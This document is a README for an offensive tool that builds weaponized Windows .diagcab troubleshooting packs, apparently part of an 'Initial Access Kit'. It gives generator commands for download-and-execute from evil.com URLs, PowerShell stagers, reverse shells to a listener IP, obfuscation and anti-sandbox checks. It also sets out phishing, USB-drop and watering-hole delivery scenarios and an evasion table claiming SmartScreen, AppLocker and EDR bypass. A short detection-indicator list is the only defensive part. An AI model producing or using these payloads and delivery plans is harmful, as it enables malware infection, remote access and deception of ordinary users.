
# Part of Initial Access Kit By AtF Security
# DiagCab Weaponizer - Windows Troubleshooting Pack Exploitation


## Overview

Windows Troubleshooting Packs (`.diagcab`) are cabinet archives containing PowerShell diagnostic scripts executed by `msdt.exe` (Microsoft Support Diagnostic Tool) -- a signed Microsoft binary. This tool generates weaponized `.diagcab` files that execute arbitrary payloads through the legitimate Windows troubleshooting interface.

The user sees a standard Windows troubleshooter UI, making this an excellent social engineering vector ("Run this diagnostic to fix your VPN/printer/network issue").

## How It Works

```
User double-clicks .diagcab
    → msdt.exe (signed Microsoft) launches
    → Troubleshooting UI displays (credible SE)
    → TS_DiagnosticScript.ps1 executes (payload)
    → Optional: TS_ResolutionScript.ps1 (cleanup/persistence)
```

### Architecture

```
weaponized.diagcab (CAB archive)
├── DiagPackage.diagpkg          # XML manifest (troubleshooter metadata)
├── TS_DiagnosticScript.ps1      # Runs during "detection" phase (PAYLOAD)
├── TS_ResolutionScript.ps1      # Runs during "resolution" phase (optional 2nd stage)
└── DiagnosticPackage.cat        # Optional catalog file (signing)
```

## Features

- **7 social engineering presets**: vpn-fix, printer-fix, network-diag, update-fix, security-check, performance, onboarding
- **Multiple payload modes**: command execution, download-and-execute, PowerShell stager, reverse shell
- **Obfuscation**: Variable randomization, string fragmentation, encoded commands
- **Anti-sandbox**: Uptime check, domain check, username check, process check
- **Cleanup**: Auto-delete diagcab after execution

## Usage

### Generate a DiagCab

```bash
# Basic command execution
python3 diagcab_forge.py --preset vpn-fix --mode cmd --command "whoami > C:\temp\out.txt"

# Download and execute
python3 diagcab_forge.py --preset printer-fix --mode download --url "https://evil.com/payload.exe" --output evil.diagcab

# PowerShell stager (base64 encoded)
python3 diagcab_forge.py --preset network-diag --mode stager --stager-url "https://evil.com/stage2.ps1"

# Reverse shell
python3 diagcab_forge.py --preset security-check --mode revshell --lhost 10.0.0.1 --lport 443

# With anti-sandbox checks
python3 diagcab_forge.py --preset vpn-fix --mode cmd --command "calc.exe" --anti-sandbox --min-uptime 600 --domain-check "CORP"

# With obfuscation
python3 diagcab_forge.py --preset update-fix --mode stager --stager-url "https://evil.com/s.ps1" --obfuscate
```

### Options

| Flag | Description |
|------|-------------|
| `--preset` | Social engineering template (vpn-fix, printer-fix, network-diag, update-fix, security-check, performance, onboarding) |
| `--mode` | Payload mode: `cmd`, `download`, `stager`, `revshell` |
| `--command` | Command to execute (cmd mode) |
| `--url` | URL for download-and-execute (download mode) |
| `--stager-url` | URL for PowerShell stager (stager mode) |
| `--lhost` | Listener IP (revshell mode) |
| `--lport` | Listener port (revshell mode) |
| `--output` | Output filename (default: auto-generated from preset) |
| `--obfuscate` | Enable PowerShell obfuscation |
| `--anti-sandbox` | Enable anti-sandbox checks |
| `--min-uptime` | Minimum system uptime in seconds (default: 600) |
| `--domain-check` | Only execute if machine is joined to this domain |
| `--cleanup` | Self-delete the diagcab after execution |
| `--resolution-cmd` | Command to run in the resolution phase (2nd stage) |

### Delivery Scenarios

```bash
# Corporate phishing - "IT Support Diagnostic"
python3 diagcab_forge.py --preset vpn-fix --mode stager --stager-url "https://cdn.legit-domain.com/update.ps1" --obfuscate --anti-sandbox --domain-check "CORPNET"

# USB drop - "System Performance Check"
python3 diagcab_forge.py --preset performance --mode download --url "https://evil.com/svc.exe" --cleanup

# Watering hole - "Security Compliance Check"
python3 diagcab_forge.py --preset security-check --mode revshell --lhost 10.0.0.1 --lport 8443 --obfuscate
```

## Evasion Profile

| Check | Status |
|-------|--------|
| SmartScreen | Bypass (msdt.exe is signed Microsoft) |
| AMSI | Partial (scripts run via msdt.exe context) |
| AppLocker/WDAC | Bypass (msdt.exe is default-allowed) |
| EDR process tree | Clean (msdt.exe → powershell.exe is legitimate) |
| Email gateway | Pass (.diagcab is rarely blocked) |
| File type association | Native (double-click opens troubleshooter) |

## Detection Indicators

- `msdt.exe` spawning `powershell.exe` with encoded commands
- `.diagcab` files in user download directories
- Temporary extraction to `%TEMP%\SDIAG_*` directories
- Network connections originating from msdt.exe child processes

## Dependencies

- Python 3.8+
- No external packages required (uses stdlib `zipfile` for CAB-compatible generation)

## Notes

- `.diagcab` files are standard CAB archives with a different extension
- msdt.exe is present on all Windows versions (7 through 11)
- The troubleshooting UI provides a legitimate-looking interaction flow
- Scripts execute with the current user's privileges
- The resolution phase can be used as a second-stage execution opportunity
